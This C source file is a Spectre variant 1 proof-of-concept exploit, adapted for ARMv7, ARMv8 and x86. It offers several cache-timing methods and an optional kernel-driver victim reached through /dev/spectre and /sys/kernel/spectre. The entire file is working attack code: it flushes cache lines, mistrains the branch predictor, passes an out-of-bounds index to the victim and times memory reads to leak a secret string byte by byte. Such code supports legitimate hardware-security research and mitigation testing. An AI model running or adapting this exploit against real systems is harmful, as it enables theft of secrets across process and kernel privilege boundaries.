/*
 * Originally imported from spectre publication
 * v1.0: Author Xavier Roumegue
 *      - Adaptation for ARMv8, ARMv7
 *      - Support of differents timing measurement methods:
 *          * HW counter
 *          * thread
 *          * lib timer
 *      - Support for kernel driver victim
 * */

#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#ifdef __x86_64__
#ifdef _MSC_VER
#include <intrin.h> /* for rdtscp and clflush */
#pragma optimize("gt",on)
#else
#include <x86intrin.h> /* for rdtscp and clflush */
#endif
#endif

#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/mman.h>
#include <string.h>
#include <sched.h>
#if defined USE_THREAD_COUNTER
#include <pthread.h>
#endif
#if defined USE_POSIX_COUNTER
#include <time.h>
#endif

/********************************************************************
Victim code.
********************************************************************/
#define ARRAY1_SIZE_OFFSET 0
#define ARRAY1_OFFSET 512
#define OFFSET_OFFSET 1024
#define ARRAY2_OFFSET 4096
#define ARRAY2_CHAR_SIZE 512
#define ARRAY2_SIZE (256 * ARRAY2_CHAR_SIZE)
#define FILE_SIZE (ARRAY2_SIZE + ARRAY2_OFFSET)
#define SECRET_OFFSET (ARRAY2_SIZE + ARRAY2_OFFSET + 4096)
#define FILE_SIZE_USER (SECRET_OFFSET + 4096)

static int leak_kernel = 0;
static int f_secret, f_gadget, f_spectre;

static uint8_t *file_map;
extern uint8_t *array1;
extern uint8_t *array2;
extern uint32_t *array1_size;

static unsigned long *offset;
static char *secret;

static const uint8_t array1_rom[160] = {
  1,
  2,
  3,
  4,
  5,
  6,
  7,
  8,
  9,
  10,
  11,
  12,
  13,
  14,
  15,
  16
};

static const char secret_rom[] = "The Magic Words are Squeamish Ossifrage.";


extern void victim_function(size_t x);

void victim_function_wrapper(size_t x)
{
    if (leak_kernel) {
        unsigned long offset_read;
        ssize_t ret;
        off_t ret_off;
        *offset = x;
        ret_off = lseek(f_gadget, 0, SEEK_SET);
        if (ret_off == -1) {
            perror("Error: ");
            exit(1);
        }
        ret = read(f_gadget, &offset_read, sizeof(unsigned long));
        if (ret == 0) {
            perror("Error: ");
            exit(1);
        }
    } else {
        victim_function(x);
    }
}

#ifdef __x86_64__
static inline void flush(void *addr) {
    _mm_clflush(addr);
}
#elif defined __arm__
static inline void flush(void *addr) {
#define CACHE_LINE_SIZE 32
    uint32_t s, e;
    s = ((uintptr_t) addr) & ~(CACHE_LINE_SIZE - 1);
    e = s + CACHE_LINE_SIZE - 4;
    __builtin___clear_cache ((void *)s, (void*)e);
}
#elif defined __aarch64__
static inline void flush(void *addr) {
	asm volatile ("DC CIVAC, %[ad]" : : [ad] "r" (addr));
	asm volatile("DSB SY");
}

#endif

#if defined USE_CPU_COUNTER
#ifdef __x86_64__
static inline uint64_t timed_read(volatile uint8_t *addr) {
    register uint64_t time1, time2;
    int junk = 0;

    time1 = __rdtscp( & junk); /* READ TIMER */
    junk = * addr; /* MEMORY ACCESS TO TIME */
    time2 = __rdtscp( & junk) - time1; /* READ TIMER & COMPUTE ELAPSED TIME */

    return time2;
}
#elif defined __arm__
/* Cortex A9 PMU counter */
static inline uint64_t timed_read(volatile uint8_t *addr) {
    register uint32_t time;
    int junk = 0;

    asm volatile ("mcr p15, 0, %0, c9, c13, 0" :: "r"(0));
    junk = * addr; /* MEMORY ACCESS TO TIME */
    asm volatile ("mrc p15, 0, %0, c9, c13, 0" : "=r"(time));
    return (uint64_t) time;
}

#elif defined __aarch64__
/* Cortex ARM V8 PMU counter */
static inline uint64_t timed_read(volatile uint8_t *addr) {
    register uint64_t time1, time2;
    int junk = 0;

    asm volatile ("isb ; mrs %0, pmccntr_el0" : "=r" (time1));
    junk = * addr; /* MEMORY ACCESS TO TIME */
    asm volatile ("isb ; mrs %0, pmccntr_el0" : "=r" (time2));

    return (uint64_t) time2 - time1;

}

#endif
#elif defined USE_THREAD_COUNTER

volatile uint64_t counter = 0;
void *inc_counter(void *a) {
#ifdef THREAD_MIGRATION
    cpu_set_t cpuset;
    int cpu = sched_getcpu();
    int ncpu;


    if (cpu == 0)
        ncpu = cpu + 1;
    else
        ncpu = cpu - 1;

    CPU_ZERO(&cpuset);       //clears the cpuset
    CPU_SET( ncpu , &cpuset); //set CPU 2 on cpuset

    if (pthread_setaffinity_np(pthread_self(), sizeof(cpuset), &cpuset)) {
        perror("pthread_setaffinity_np: ");
    }

    printf("Counter thread running on %d, migrated from %d\n", ncpu, cpu);
#endif
    while (1) {
        counter++;
        __sync_synchronize();
    }
}

// timing and flush methods copied from https://github.com/lgeek/spec_poc_arm
static uint64_t timed_read(volatile uint8_t *addr) {
    uint64_t ns = counter;
    uint64_t delta;
    int junk = 0;

retry_read:
    __sync_synchronize();
    junk = *addr;
    __sync_synchronize();
    delta = counter - ns;
    if (delta == 0)
        goto retry_read;
    return delta;
}

#elif defined USE_POSIX_COUNTER

static void timespec_subtract (struct timespec *result, struct timespec *end, struct timespec *start)
{
  result->tv_sec = end->tv_sec - start->tv_sec;
  result->tv_nsec = end->tv_nsec - start->tv_nsec;
}

static uint64_t timed_read(volatile uint8_t *addr) {
    uint64_t delta;
    struct timespec tp_s, tp_e, tp_d;
    int junk = 0;

    clock_gettime(CLOCK_REALTIME, &tp_s);
    junk = *addr;
    clock_gettime(CLOCK_REALTIME, &tp_e);
    timespec_subtract(&tp_d, &tp_e, &tp_s);
    delta =
        (uint64_t) ((tp_d.tv_sec * 1000000000ULL) + tp_d.tv_nsec);

    return delta;
}
#endif

uint64_t latency_threshold;
uint64_t measure_latency(void) {
    uint64_t ns;
    uint64_t min, max;
    uint32_t junk;
    volatile uint8_t *ptr = &array1[0];

#define NR_MEASUREMENTS 1000000
    ns = 0;
    for (int r = 0; r < NR_MEASUREMENTS; r++) {
        flush(&array1[0]);
        ns += timed_read(&array1[0]);
    }
#ifdef VERBOSE
    printf("cumulating %llu cycles for max measurements \n", ns);
#endif
    max = ns / NR_MEASUREMENTS;

    ns = 0;
    for (int r = 0; r < NR_MEASUREMENTS; r++) {
        junk &= *ptr;
        ns += timed_read(ptr);
    }

#ifdef VERBOSE
    printf("cumulating %llu cycles for min measurements\n", ns);
#endif
    min = ns / NR_MEASUREMENTS;
#ifdef VERBOSE
    printf("Latency: max %llu, min %llu\n", max, min);
#endif
    return (max - min)/8 + min;
}

/********************************************************************
Analysis code
********************************************************************/
/* assume cache hit if time <= threshold */
#define CACHE_HIT_THRESHOLD latency_threshold
/* Report best guess in value[0] and runner-up in value[1] */
void readMemoryByte(size_t malicious_x, uint8_t value[2], int score[2]) {
  static int results[256];
  int tries, i, j, k, mix_i, junk = 0;
  size_t training_x, x;
  register uint64_t time;
  volatile uint8_t * addr;

  for (i = 0; i < 256; i++)
    results[i] = 0;
  for (tries = 999; tries > 0; tries--) {

    /* Flush array2[256*(0..255)] from cache */
    for (i = 0; i < 256; i++)
      flush( & array2[i * ARRAY2_CHAR_SIZE]); /* intrinsic for clflush instruction */

    /* 30 loops: 5 training runs (x=training_x) per attack run (x=malicious_x) */
    training_x = tries % *array1_size;
    for (j = 29; j >= 0; j--) {
      flush( array1_size);
      for (volatile int z = 0; z < 100; z++) {} /* Delay (can also mfence) */

      /* Bit twiddling to set x=training_x if j%6!=0 or malicious_x if j%6==0 */
      /* Avoid jumps in case those tip off the branch predictor */
      x = ((j % 6) - 1) & ~0xFFFF; /* Set x=FFF.FF0000 if j%6==0, else x=0 */
      x = (x | (x >> 16)); /* Set x=-1 if j&6=0, else x=0 */
      x = training_x ^ (x & (malicious_x ^ training_x));

      /* Call the victim! */
      victim_function_wrapper(x);

    }

    /* Time reads. Order is lightly mixed up to prevent stride prediction */
    for (i = 0; i < 256; i++) {
      mix_i = ((i * 167) + 13) & 255;
      addr = & array2[mix_i * ARRAY2_CHAR_SIZE];
      time = timed_read(addr);
      if (time <= CACHE_HIT_THRESHOLD && mix_i != array1[tries % *array1_size])
        results[mix_i]++; /* cache hit - add +1 to score for this value */
    }

    /* Locate highest & second-highest results results tallies in j/k */
    j = k = -1;
    for (i = 0; i < 256; i++) {
      if (j < 0 || results[i] >= results[j]) {
        k = j;
        j = i;
      } else if (k < 0 || results[i] >= results[k]) {
        k = i;
      }
    }
    if (results[j] >= (2 * results[k] + 5) || (results[j] == 2 && results[k] == 0))
      break; /* Clear success if best is > 2*runner-up + 5 or 2/0) */
  }
  results[0] ^= junk; /* use junk so code above won’t get optimized out*/
  value[0] = (uint8_t) j;
  score[0] = results[j];
  value[1] = (uint8_t) k;
  score[1] = results[k];
}

#define SPECTRE_SECRET_FILE "/sys/kernel/spectre/secret"
#define SPECTRE_GADGET_FILE "/sys/kernel/spectre/gadget"
int main(int argc,
  const char * * argv) {
  unsigned long malicious_x;
  int i, score[2], len = 40;
  uint8_t value[2];
  char secret_cheat[4096];
  uint8_t *addr_spectre;
  const char secret_to_guess[128];

  int cpu = sched_getcpu();
  printf("Spectre V1: Running on cpu %d\n", cpu);
#ifdef USE_CPU_COUNTER
  printf("Using hardware CPU counters to estimate timing\n");
#elif defined USE_THREAD_COUNTER
  printf("Using counting thread to estimate timing\n");
#elif defined USE_POSIX_COUNTER
  printf("Using posix counter to estimate timing\n");
#endif

  if (access(SPECTRE_SECRET_FILE, R_OK) != -1) {
    leak_kernel = 1;
    f_secret = open(SPECTRE_SECRET_FILE, O_RDONLY);
    if (f_secret == -1) {
        perror("Error: ");
        return -1;
    }
    read(f_secret, (void *)secret_cheat, sizeof(secret_cheat));
    sscanf(secret_cheat, "%llx %[^\n]s", &malicious_x, secret_to_guess);
    len = strlen(secret_to_guess);
    f_spectre = open("/dev/spectre", O_RDWR);
    if (f_spectre == -1) {
        perror("Error: ");
        return -1;
    }

    addr_spectre = mmap(NULL, FILE_SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, f_spectre, 0);
    if (addr_spectre == MAP_FAILED) {
        perror("mmap error: ");
        return -1;
    }
    array2 = &addr_spectre[ARRAY2_OFFSET];
    array1 = &addr_spectre[ARRAY1_OFFSET];
    offset = (unsigned long *)&addr_spectre[OFFSET_OFFSET];
    array1_size = (unsigned int*)&addr_spectre[ARRAY1_SIZE_OFFSET];

    f_gadget = open(SPECTRE_GADGET_FILE, O_RDONLY);
    if (f_gadget == -1) {
        perror("Error: ");
        return -1;
    }
  } else {
    file_map = malloc(FILE_SIZE_USER);
    if (!file_map) {
        printf("Error while requesting device memory\n");
        return -1;
    }
    array1_size = (unsigned int *)&file_map[ARRAY1_SIZE_OFFSET];
    array1 = &file_map[ARRAY1_OFFSET];
    array2 = &file_map[ARRAY2_OFFSET];
    offset = (unsigned long *)&file_map[OFFSET_OFFSET];
    secret = &file_map[SECRET_OFFSET];
    memcpy(secret, secret_rom, sizeof(secret_rom));

    memcpy(array1, array1_rom, sizeof(array1_rom));
    *array1_size = 16;

    malicious_x = (unsigned long)(secret - (char * ) array1);
  }


  for (i = 0; i < ARRAY2_SIZE; i++)
    array2[i] = 'A'; /* write to array2 so in RAM not copy-on-write zero pages */


#if defined USE_THREAD_COUNTER
  pthread_t inc_counter_thread;
  if (pthread_create(&inc_counter_thread, NULL, inc_counter, NULL)) {
      fprintf(stderr, "Error creating thread\n");
      return 1;
  }
    // let the bullets fly a bit ....
  while (counter < 10000000);
    __sync_synchronize();
#endif

retry:
  latency_threshold = measure_latency();
  if (latency_threshold == 0) {
        fprintf(stderr, "Unreliable access timing\n");
        goto retry;
  }
  printf("Cache hit threshold estimated at %llu counter ticks\n", latency_threshold);

  printf("Reading %d bytes:\n", len);
  while (--len >= 0) {
    printf("Reading at malicious_x = %p... ", (void * ) malicious_x);
    readMemoryByte(malicious_x++, value, score);
    printf("%s: ", (score[0] >= 2 * score[1] ? "Success" : "Unclear"));
    printf("0x%02X=’%c’ score=%d ", value[0],
      (value[0] > 31 && value[0] < 127 ? value[0] : '?'), score[0]);
    if (score[1] > 0)
      printf("(second best: 0x%02X score=%d)", value[1], score[1]);
    printf("\n");
  }

  if (leak_kernel) {
    close(f_secret);
    close(f_gadget);
    close(f_spectre);
  } else {
    free(file_map);
  }
  return (0);
}
